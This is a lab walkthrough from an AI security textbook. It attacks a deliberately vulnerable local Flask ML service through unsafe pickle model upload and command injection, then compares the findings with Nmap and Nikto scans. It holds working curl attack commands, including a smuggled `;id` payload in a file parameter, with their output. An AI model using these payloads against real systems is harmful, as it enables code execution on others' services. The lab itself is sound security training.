# Lab 4.1: Attack a vulnerable ML service (and probe it with DAST)

Part of the labs for the book *Practical AI Security Specialist* by Michael Davids.
Repository: https://github.com/michaelolumidedavids/practical-ai-security-labs

| | |
|---|---|
| Time | 30 minutes |
| Level | intermediate |
| Tools | curl, Nmap, Nikto |
| Folder | chapter-04/lab-04-01-attack-ml-service |
| Python environment | main lab environment (`~/aisec/venv`) |

**Goal.** Exploit three classic weaknesses in an ML API (unsafe model loading, command injection and an exposed debugger), then see what automated dynamic scanners notice.

## Scenario challenge

**Pentest the fraud model's API before go-live**

A fintech's data science team built a Flask service that scores loan applications and lets staff upload new model versions. It is due to go live on Friday. You are asked for a quick penetration test, and the team also wants to know what an automated scanner would have found on its own.

**Your brief**

- Exploit the unsafe model upload to run code on the service.
- Exploit the command injection.
- Scan the service with Nmap and Nikto and compare their findings with yours.

**Done when**

- You achieved code execution twice by different routes.
- You can say which issues the scanners found and which they missed.
- You can explain why manual testing and DAST both matter.

Try to build it yourself first. The solution walkthrough below shows one complete way to do it.

## Files in this folder

- `ml_service/`

## Before you start

1. This lab uses 2 terminals: **Terminal 1** runs the vulnerable service (app.py), left running; **Terminal 2** runs the attacks and scanners. Open the first with Ctrl + Alt + T and each extra one as a tab with Ctrl + Shift + T. Run the commands below in **every** terminal you open.
2. Go to the lab folder, switch on the right Python environment and list the files:

   ```bash
   cd ~/aisec/labs/chapter-04/lab-04-01-attack-ml-service
   source ~/aisec/venv/bin/activate
   ls
   ```
   Your prompt now starts with `(venv)`.
3. Your VM password, because some steps use `sudo`.
4. Internet access in the VM. Check: `curl -sI https://pypi.org | head -1` must print a line containing `200`.

## Solution walkthrough

### Step 1: Terminal 1: start the vulnerable service and leave it running

Nmap and Nikto were installed during Lab 0.1. If you skipped that step, run `sudo apt -y install nmap nikto` first. Then:

*Terminal 1:*
```bash
cd ml_service
python app.py
```

Flask prints `Debugger is active!` and `Running on http://127.0.0.1:5000`. Leave this terminal alone.

> **Watch out.** This service listens on all interfaces with a debug console enabled. That is why the lab VM uses NAT networking. Stop it as soon as you finish.

### Step 2: Exploit: upload a "model" that runs code

The `/predict` endpoint unpickles whatever you send. Switch to Terminal 2 and send the booby-trapped model from Chapter 3 (a copy is in `ml_service/models/sentiment_v2.pkl`):

*Terminal 2:*
```bash
cd ml_service
rm -f /tmp/lab3_6_pwned.txt
curl -s -X POST -H "Content-Type: application/octet-stream" \
     --data-binary @models/sentiment_v2.pkl http://127.0.0.1:5000/predict | head -c 80
cat /tmp/lab3_6_pwned.txt
```

*Output:*
```text
{ "result": "{'weights': {'layer1': array([[0.95 ...
model loaded: code ran
```

### Step 3: Exploit: command injection

*Terminal 2:*
```bash
curl -s "http://127.0.0.1:5000/convert?file=x.onnx;id"
```

*Output (your user name will differ):*
```text
uid=1000(student) gid=1000(student) groups=1000(student),27(sudo),...
```

The `;` ended the intended command and started `id`. The code built a shell command from user input with `shell=True`.

### Step 4: Scan it like an outsider would

*Terminal 2:*
```bash
nmap -sV -p 5000 127.0.0.1
nikto -h http://127.0.0.1:5000 -maxtime 120s
```

*Output (excerpts):*
```text
PORT     STATE SERVICE VERSION
5000/tcp open  upnp?
...
+ Server: Werkzeug/3.1.9 Python/3.12.3
+ The anti-clickjacking X-Frame-Options header is not present.
+ OSVDB-3092: /console: This might be interesting...
```

Nikto found the Werkzeug debug console (`/console`), which allows running Python in the browser if its PIN is guessed or leaked. It did *not* find the pickle or command-injection flaws: those sit behind specific parameters and payloads. DAST finds configuration problems well; code flaws need SAST (next lab). Click Terminal 1 and press Ctrl + C to stop the service.

## You are done when

You exploited unsafe deserialisation and command injection, and you saw which flaws a dynamic scanner can and cannot see.

## Where this fits in the book

This lab is in Chapter 8 (Hands-On Labs). It practises these reading sections:

- Section 4.2 The ML pipeline and its attack surface: the ML pipeline attack surface
- Section 4.4 The DevSecOps toolbox for AI: DAST in the DevSecOps toolbox
- Section LLM05 Supply Chain Vulnerabilities: unsafe model loading

---
The book explains the ideas behind this lab. Found a problem? Run `cd ~/aisec/labs && git pull` to get the latest version of the files.
